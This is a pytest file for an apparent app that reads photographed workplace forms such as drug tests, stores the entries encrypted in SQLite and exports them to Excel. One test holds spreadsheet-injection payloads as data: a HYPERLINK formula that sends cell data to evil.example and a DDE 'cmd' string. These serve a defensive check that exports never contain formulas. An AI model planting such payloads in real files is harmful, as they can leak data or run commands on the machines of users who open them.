import io
import json
import sqlite3
from datetime import date
from types import SimpleNamespace

import pytest
from openpyxl import load_workbook
from PIL import Image
from pydantic import ValidationError

from drugtest_import import extract
from drugtest_import.crypto import Cipher, ConfigError, generate_key, hash_password, verify_password
from drugtest_import.forms import (DRUG_TEST, EQUIPMENT_INSPECTION, SAFETY_INCIDENT, TRAINING_SIGNOFF, FieldDef,
                                   FormTemplate, extraction_model, extraction_values, make_key, normalize,
                                   normalize_date, validate)
from drugtest_import.storage import Database, FormInUse


KEY = generate_key()
GOOD = {"employee_id": "emp005", "name": " Bob  Wilson ", "department": "Sales", "test_date": "9/18/2025",
        "test_type": "urine", "result": "NEGATIVE", "notes": "Pre-employment screen"}


# --- form definitions --------------------------------------------------------

@pytest.mark.parametrize("raw,expected", [
    ("9/14/2025", "2025-09-14"), ("09-14-25", "2025-09-14"), ("2025-09-14", "2025-09-14"),
    ("Sept 14, 2025", None), ("Sep 14, 2025", "2025-09-14"), ("13/40/2025", None), ("garbage", None),
])
def test_normalize_date(raw, expected):
    assert normalize_date(raw) == expected


def test_normalize_canonicalises_fields():
    record = normalize(DRUG_TEST, {**GOOD, "unknown": "dropped"})
    assert record == {"employee_id": "EMP005", "name": "Bob Wilson", "department": "Sales", "test_date": "2025-09-18",
                      "test_type": "Urine", "result": "Negative", "notes": "Pre-employment screen"}
    assert validate(DRUG_TEST, record, today=date(2025, 10, 1)) == {}


def test_validate_flags_problems():
    record = normalize(DRUG_TEST, {**GOOD, "name": "", "test_date": "soon", "result": "Negatve",
                                   "test_type": "Sweat", "employee_id": "EMP_5"})
    problems = validate(DRUG_TEST, record, today=date(2025, 10, 1))
    assert set(problems) == {"name", "test_date", "result", "test_type", "employee_id"}
    assert "future" in validate(DRUG_TEST, normalize(DRUG_TEST, GOOD), today=date(2025, 9, 1))["test_date"]


def test_number_and_length_validation():
    record = normalize(TRAINING_SIGNOFF, {"employee_name": "A", "course": "Forklift", "completed_on": "2025-01-02",
                                          "outcome": "passed", "hours": "1,234.50"})
    assert record["hours"] == "1234.5" and record["outcome"] == "Passed"
    assert validate(TRAINING_SIGNOFF, {**record, "hours": "lots"})["hours"] == "Must be a number"
    assert "Too long" in validate(TRAINING_SIGNOFF, {**record, "course": "x" * 201})["course"]


@pytest.mark.parametrize("form", [DRUG_TEST, SAFETY_INCIDENT, TRAINING_SIGNOFF, EQUIPMENT_INSPECTION])
def test_built_in_forms_are_consistent(form):
    assert FormTemplate.model_validate_json(form.model_dump_json()) == form
    assert form.flag_values and form.duplicate_keys and form.date_field


def test_form_template_validation():
    with pytest.raises(ValidationError, match="unique"):
        FormTemplate(key="x", name="X", fields=[FieldDef(key="a", label="A"), FieldDef(key="a", label="B")])
    with pytest.raises(ValidationError, match="choice"):
        FieldDef(key="a", label="A", type="choice")
    with pytest.raises(ValidationError, match="date field"):
        FormTemplate(key="x", name="X", fields=[FieldDef(key="a", label="A")], date_field="a")
    with pytest.raises(ValidationError, match="reserved"):
        FieldDef(key="uncertain_fields", label="A")
    form = FormTemplate(key="x", name="X", fields=[FieldDef(key="s", label="S", type="choice", choices=["Ok", "Bad", " ok "])],
                        flag_field="s", flag_values=["bad", "missing"])
    assert form.fields[0].choices == ["Ok", "Bad"] and form.flag_values == ["Bad"]


def test_make_key():
    assert make_key("Employee ID") == "employee_id"
    assert make_key("Employee ID", {"employee_id"}) == "employee_id_2"
    assert make_key("2nd shift?") == "f_2nd_shift"
    assert make_key("!!!") == "field"
    assert make_key("Uncertain fields") == "uncertain_fields_value"


def test_extraction_model_uses_field_keys_even_when_they_clash_with_pydantic():
    form = FormTemplate(key="odd", name="Odd", fields=[FieldDef(key="model_config", label="Config"),
                                                       FieldDef(key="json", label="Json")])
    model = extraction_model(form)
    schema = model.model_json_schema()
    assert set(schema["properties"]) == {"model_config", "json", "uncertain_fields"}
    parsed = model.model_validate({"model_config": "a", "json": None, "uncertain_fields": ["json"]})
    assert extraction_values(form, parsed) == ({"model_config": "a", "json": None}, ["json"])


# --- extraction ----------------------------------------------------------------

def png_file(size=(3000, 2000)):
    buffer = io.BytesIO()
    Image.new("RGB", size, "yellow").save(buffer, format="PNG")
    buffer.seek(0)
    return buffer


def test_extract_fields_through_real_sdk(monkeypatch):
    """Runs the real Anthropic SDK (optional engine) against a fake HTTP server to check the request and parsing."""
    anthropic = pytest.importorskip("anthropic")
    try:
        import httpx2 as httpx
    except ImportError:  # older SDKs use httpx
        import httpx
    monkeypatch.setattr(extract, "ENGINE", "anthropic")
    monkeypatch.setattr(extract, "MODEL", "claude-opus-5-5")
    sent = {}

    def handler(request):
        sent.update(json.loads(request.content))
        answer = {**GOOD, "department": None, "uncertain_fields": ["result"]}
        return httpx.Response(200, json={
            "id": "msg_1", "type": "message", "role": "assistant", "model": sent["model"],
            "content": [{"type": "text", "text": json.dumps(answer)}], "stop_reason": "end_turn",
            "stop_sequence": None, "usage": {"input_tokens": 1800, "output_tokens": 350, "cache_read_input_tokens": 200},
        })

    client = anthropic.Anthropic(api_key="test", http_client=anthropic.DefaultHttpxClient(transport=httpx.MockTransport(handler)))
    values, uncertain = extract.extract_fields(png_file(), DRUG_TEST, client=client)
    assert values["name"] == " Bob  Wilson " and values["department"] is None and uncertain == ["result"]
    content = sent["messages"][0]["content"]
    assert content[0]["source"]["media_type"] == "image/jpeg"
    assert "test_type: Test type. Specimen type. One of: Urine" in content[1]["text"]
    schema = sent["output_config"]["format"]["schema"]
    assert set(schema["properties"]) == set(DRUG_TEST.keys) | {"uncertain_fields"}
    assert sent["fallbacks"] == "default"

    reading = extract.read_form(png_file(), DRUG_TEST, client=client)
    assert (reading.model, reading.input_tokens, reading.output_tokens) == ("claude-opus-5-5", 2000, 350)


class FakeClient:
    def __init__(self, response):
        self.beta = SimpleNamespace(messages=SimpleNamespace(parse=lambda **kwargs: response))


@pytest.mark.parametrize("stop_reason", ["refusal", "max_tokens"])
def test_extract_fields_raises_on_bad_stop(stop_reason, monkeypatch):
    pytest.importorskip("anthropic")
    monkeypatch.setattr(extract, "ENGINE", "anthropic")
    client = FakeClient(SimpleNamespace(stop_reason=stop_reason, parsed_output=None))
    with pytest.raises(extract.ExtractionError):
        extract.extract_fields(png_file((10, 10)), DRUG_TEST, client=client)


# --- storage ---------------------------------------------------------------

@pytest.fixture
def store(tmp_path):
    store = Database(str(tmp_path / "records.db"), Cipher(KEY))
    yield store
    store.close()


def add(store, form=DRUG_TEST, **overrides):
    return store.add_entry(form, normalize(form, {**GOOD, **overrides}), "tester")


def test_built_in_forms_seeded(store):
    assert {f.key for f in store.forms()} == {"drug-test", "safety-incident", "training-signoff", "equipment-inspection"}


def test_entry_round_trip(store):
    store.add_entry(DRUG_TEST, normalize(DRUG_TEST, {**GOOD, "employee_id": "007123"}), "tester",
                    source_file="/private/photos/note1.jpg")
    [entry] = store.entries("drug-test")
    assert entry["values"]["employee_id"] == "007123"
    assert entry["source_file"] == "note1.jpg"  # full path not stored
    assert store.count() == 1 and store.count("drug-test") == 1 and store.count("safety-incident") == 0


def test_find_duplicate(store):
    record = normalize(DRUG_TEST, GOOD)
    assert store.find_duplicate(DRUG_TEST, record) is None
    add(store)
    assert store.find_duplicate(DRUG_TEST, {**record, "employee_id": "OTHER", "result": "Positive"})
    assert store.find_duplicate(DRUG_TEST, {**record, "test_type": "Hair"}) is None
    form = FormTemplate.model_validate({**DRUG_TEST.model_dump(), "fields": [
        {**f.model_dump(), "duplicate_check": f.key in ("employee_id", "test_date")} for f in DRUG_TEST.fields]})
    store.save_form(form, "tester")  # changing duplicate fields re-indexes existing entries
    assert store.find_duplicate(form, {**record, "name": "Someone Else"})
    assert store.find_duplicate(form, {**record, "employee_id": None}) is None


def test_saving_forms_protects_existing_data(store):
    add(store)
    without_notes = DRUG_TEST.model_copy(update={"fields": DRUG_TEST.fields[:-1]})
    with pytest.raises(FormInUse, match="Notes"):
        store.save_form(without_notes, "tester")
    retyped = DRUG_TEST.model_copy(update={"fields": DRUG_TEST.fields[:-1] + [FieldDef(key="notes", label="Notes", type="number")]})
    with pytest.raises(FormInUse, match="type"):
        store.save_form(retyped, "tester")
    relabelled = DRUG_TEST.model_copy(update={"fields": DRUG_TEST.fields[:-1] + [FieldDef(key="notes", label="Comments", type="longtext")]})
    store.save_form(relabelled, "tester")
    assert store.get_form("drug-test").field("notes").label == "Comments"
    with pytest.raises(FormInUse):
        store.delete_form("drug-test", "tester")
    store.delete_form("safety-incident", "tester")
    assert store.get_form("safety-incident") is None


def test_import_csv(store, tmp_path):
    path = tmp_path / "old.csv"
    path.write_text("EmployeeID,Name,Department,TestDate,TestType,Result,Notes\n"
                    ",John Doe,HR,9/15/2025,urine,negative,ok\n"
                    "EMP9,,IT,2025-09-15,Blood,Pending,missing name\n")
    assert store.import_csv(str(path), "tester") == (1, 1)
    [entry] = store.entries("drug-test")
    assert entry["values"]["test_date"] == "2025-09-15" and entry["values"]["test_type"] == "Urine"

    path.write_text("Equipment ID,Inspection date,Inspector,Status\nfl-3,2025-03-01,Ana,needs repair\n")
    assert store.import_csv(str(path), "tester", EQUIPMENT_INSPECTION) == (1, 0)
    assert store.entries("equipment-inspection")[0]["values"]["status"] == "Needs repair"


def test_export_xlsx(store, tmp_path):
    add(store, employee_id="007123")
    add(store, name="Ann Lee", result="Positive")
    path = tmp_path / "out.xlsx"
    assert store.export_xlsx(str(path), DRUG_TEST) == 2
    ws = load_workbook(path).active
    assert [c.value for c in ws[1]][:7] == [f.label for f in DRUG_TEST.fields]
    assert ws["A3"].value == "007123"  # newest first
    assert ws["D2"].value.date() == date(2025, 9, 18)
    assert ws["F2"].value == "Positive"
    assert ws.freeze_panes == "A2" and ws.title == "Drug test"


def test_sensitive_fields_encrypted_at_rest(store, tmp_path):
    add(store, employee_id="ZQ7781")
    store.create_upload("bob_wilson_note.png", b"image-bytes", "drug-test", "tester")
    raw = open(store.path, "rb").read()
    for secret in (b"Bob Wilson", b"ZQ7781", b"Pre-employment", b"bob_wilson"):
        assert secret not in raw
    # Choice values like "Negative" also appear in form definitions, so check the data rows themselves
    rows = store.conn.execute("SELECT * FROM entries UNION ALL SELECT id, form_key, filename, status, "
                              "extraction, error, uploaded_by, created_at FROM uploads").fetchall()
    stored = b"".join(v if isinstance(v, bytes) else str(v).encode() for row in rows for v in row)
    assert b"Negative" not in stored and b"Urine" not in stored
    [upload_file] = (tmp_path / "uploads").iterdir()
    assert b"image-bytes" not in upload_file.read_bytes()


def test_migrates_drug_test_tables_from_earlier_version(tmp_path):
    cipher = Cipher(KEY)
    path = str(tmp_path / "v1.db")
    conn = sqlite3.connect(path)
    conn.executescript("""
        CREATE TABLE meta (key TEXT PRIMARY KEY, value BLOB);
        CREATE TABLE records (id INTEGER PRIMARY KEY, employee_id BLOB, employee_index TEXT, name BLOB NOT NULL,
            name_index TEXT NOT NULL, department TEXT, test_date TEXT NOT NULL, test_type TEXT NOT NULL,
            result BLOB NOT NULL, notes BLOB, source_file BLOB, created_at TEXT NOT NULL, created_by TEXT NOT NULL);
        CREATE TABLE uploads (id TEXT PRIMARY KEY, filename BLOB NOT NULL, status TEXT NOT NULL, extraction BLOB,
            error TEXT, uploaded_by TEXT NOT NULL, created_at TEXT NOT NULL);
    """)
    conn.execute("INSERT INTO meta VALUES ('key_check', ?)", (cipher.encrypt("ok"),))
    conn.execute(
        "INSERT INTO records (employee_id, name, name_index, department, test_date, test_type, result, notes, "
        "source_file, created_at, created_by) VALUES (?, ?, 'x', 'HR', '2025-09-15', 'Urine', ?, NULL, ?, "
        "'2025-09-16T00:00:00+00:00', 'maria')",
        (cipher.encrypt("EMP1"), cipher.encrypt("John Doe"), cipher.encrypt("Negative"), cipher.encrypt("a.jpg")))
    conn.execute("INSERT INTO uploads VALUES ('6f0b2c58-4a8e-4e8e-9d6f-0f6a4a0d2b11', ?, 'ready', NULL, NULL, 'maria', 'now')",
                 (cipher.encrypt("note.png"),))
    conn.commit()
    conn.close()

    db = Database(path, cipher)
    [entry] = db.entries("drug-test")
    assert entry["values"] == {"employee_id": "EMP1", "name": "John Doe", "department": "HR", "test_date": "2025-09-15",
                               "test_type": "Urine", "result": "Negative", "notes": None}
    assert (entry["source_file"], entry["entered_by"]) == ("a.jpg", "maria")
    assert db.find_duplicate(DRUG_TEST, entry["values"])
    [upload] = db.pending_uploads()
    assert (upload["form_key"], upload["status"], upload["filename"]) == ("drug-test", "reading", "note.png")
    db.close()
    Database(path, cipher).close()  # re-opening a migrated database is a no-op


def test_wrong_key_rejected(store):
    store.close()
    with pytest.raises(ConfigError):
        Database(store.path, Cipher(generate_key()))


def test_audit_log_is_append_only(store):
    store.log("tester", "something")
    with pytest.raises(sqlite3.DatabaseError):
        store.conn.execute("DELETE FROM audit_log")
    with pytest.raises(sqlite3.DatabaseError):
        store.conn.execute("UPDATE audit_log SET actor = 'x'")


def test_upload_lifecycle(store):
    upload_id = store.create_upload("/x/note.png", b"data", "drug-test", "tester")
    assert store.get_upload(upload_id)["status"] == "reading"
    store.set_extraction(upload_id, {"values": {"name": "Bob"}, "uncertain": []})
    upload = store.get_upload(upload_id)
    assert (upload["status"], upload["extraction"]["values"], upload["filename"]) == ("ready", {"name": "Bob"}, "note.png")
    assert store.upload_image(upload_id) == b"data"
    store.delete_upload(upload_id)
    assert store.get_upload(upload_id) is None and store.pending_uploads() == []


def test_users(store):
    with pytest.raises(ValueError):
        store.create_user("amy", "short", "viewer", "tester")
    user_id = store.create_user("amy", "long-enough-pw", "viewer", "tester")
    with pytest.raises(ValueError):
        store.create_user("AMY", "long-enough-pw", "viewer", "tester")
    store.update_user(user_id, "tester", role="admin", active=False)
    user = store.get_user_by_name("Amy")
    assert (user["role"], user["active"]) == ("admin", 0)


def test_password_hashing():
    stored = hash_password("correct horse battery")
    assert verify_password("correct horse battery", stored)
    assert not verify_password("wrong", stored)
    assert not verify_password("x", "garbage")


def test_update_entry_keeps_history(store):
    entry_id = add(store)
    record = store.get_entry(entry_id)["values"]
    assert store.update_entry(DRUG_TEST, entry_id, record, "tester") == []  # no change, no version
    changed = store.update_entry(DRUG_TEST, entry_id, {**record, "result": "Positive", "test_date": "2025-09-17"}, "editor")
    assert changed == ["test_date", "result"]
    entry = store.get_entry(entry_id)
    assert entry["values"]["result"] == "Positive" and entry["entered_by"] == "tester"
    [old] = store.entry_history(entry_id)
    assert old["values"]["result"] == "Negative" and old["replaced_by"] == "editor"
    # Duplicate index and sort date follow the new values
    assert store.find_duplicate(DRUG_TEST, {**record, "test_date": "2025-09-17"})
    assert store.find_duplicate(DRUG_TEST, record) is None
    assert store.find_duplicate(DRUG_TEST, entry["values"], exclude_id=entry_id) is None
    assert store.conn.execute("SELECT record_date FROM entries").fetchone()[0] == "2025-09-17"
    audit = store.audit_entries()[0]
    assert (audit["action"], audit["detail"]) == ("entry.update", "changed: Test date, Result")
    assert b"Positive" not in b"".join(store.conn.execute("SELECT data FROM entry_versions").fetchone())
    with pytest.raises(ValueError):
        store.update_entry(SAFETY_INCIDENT, entry_id, {}, "tester")  # wrong form type


def test_delete_entry(store):
    entry_id = add(store)
    store.update_entry(DRUG_TEST, entry_id, {**store.get_entry(entry_id)["values"], "notes": "x"}, "tester")
    store.delete_entry(entry_id, "boss", "entered twice")
    assert store.get_entry(entry_id) is None and store.entry_history(entry_id) == []
    assert store.audit_entries()[0]["detail"] == "reason: entered twice"
    with pytest.raises(ValueError):
        store.delete_entry(entry_id, "boss", "again")


def test_export_never_writes_formulas(store, tmp_path):
    form = FormTemplate.model_validate({**DRUG_TEST.model_dump(), "fields": [
        {**f.model_dump(), "label": "=SUM(1,1)" if f.key == "department" else f.label} for f in DRUG_TEST.fields]})
    store.save_form(form, "tester")
    attack = '=HYPERLINK("http://evil.example/?"&A2,"Click")'
    store.add_entry(form, normalize(form, {**GOOD, "name": attack, "notes": "@SUM(1+1)"}), "=cmd|' /C calc'!A0",
                    source_file="=1+cmd.png")
    path = tmp_path / "out.xlsx"
    store.export_xlsx(str(path), form)
    ws = load_workbook(path).active
    cells = [c for row in ws.iter_rows() for c in row]
    assert all(c.data_type != "f" for c in cells)
    values = {c.value for c in cells}
    assert {attack, "=SUM(1,1)", "=1+cmd.png", "=cmd|' /C calc'!A0", "@SUM(1+1)"} <= values  # text kept exactly


def test_numbers_never_use_scientific_notation():
    form = TRAINING_SIGNOFF
    for raw, expected in [("100", "100"), ("10", "10"), ("1,000", "1000"), ("2.50", "2.5"), ("1e3", "1000")]:
        assert normalize(form, {"hours": raw})["hours"] == expected
    base = {"employee_name": "A", "course": "B", "completed_on": "2025-01-02", "outcome": "Passed"}
    for bad in ("NaN", "Infinity", "-inf"):
        assert validate(form, normalize(form, {**base, "hours": bad}))["hours"] == "Must be a number"


def test_ids_drop_spaces_and_spreadsheet_decimals():
    assert normalize(DRUG_TEST, {"employee_id": "emp 005"})["employee_id"] == "EMP005"
    assert normalize(DRUG_TEST, {"employee_id": "911911.0"})["employee_id"] == "911911"
    assert normalize(DRUG_TEST, {"employee_id": "12.5"})["employee_id"] == "12.5"  # still flagged as invalid


def test_legacy_csv_with_float_ids_imports_everything(store, tmp_path):
    path = tmp_path / "old.csv"  # pandas wrote IDs as floats when any row had a blank ID
    path.write_text("EmployeeID,Name,Department,TestDate,TestType,Result,Notes\n"
                    "911911.0,Peter Brifon,IT,2025-09-14,Blood,Negative,Random test\n"
                    ",John Doe,HR,2025-09-15,Urine,Negative,\n")
    assert store.import_csv(str(path), "tester") == (2, 0)
    assert {e["values"]["employee_id"] for e in store.entries("drug-test")} == {"911911", None}


def test_saving_an_upload_twice_only_creates_one_record(store):
    upload_id = store.create_upload("note.png", b"img", "drug-test", "tester")
    values = normalize(DRUG_TEST, GOOD)
    assert store.save_upload_as_entry(upload_id, DRUG_TEST, values, "amy") is not None
    assert store.save_upload_as_entry(upload_id, DRUG_TEST, values, "bob") is None
    assert store.count() == 1 and store.get_upload(upload_id) is None
    assert store.entries("drug-test")[0]["source_file"] == "note.png"


def test_end_sessions_and_old_databases_get_session_version(tmp_path):
    path = str(tmp_path / "old.db")
    conn = sqlite3.connect(path)
    conn.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT NOT NULL UNIQUE COLLATE NOCASE, "
                 "password_hash TEXT NOT NULL, role TEXT NOT NULL, active INTEGER NOT NULL DEFAULT 1, "
                 "created_at TEXT NOT NULL, last_login TEXT)")
    conn.execute("INSERT INTO users (username, password_hash, role, created_at) VALUES ('amy', 'x', 'admin', 'now')")
    conn.commit()
    conn.close()
    db = Database(path, Cipher(KEY))
    user = db.get_user_by_name("amy")
    assert user["session_version"] == 0
    db.end_sessions(user["id"])
    db.update_user(user["id"], "t", password="another-long-password")
    assert db.get_user(user["id"])["session_version"] == 2
    db.close()


def test_huge_images_are_refused_before_decoding():
    big = io.BytesIO()
    Image.new("1", (12000, 12000)).save(big, format="PNG")  # 144 MP in a tiny file
    big.seek(0)
    with pytest.raises(extract.ExtractionError, match="far larger than a phone photo"):
        extract.encode_image(big)
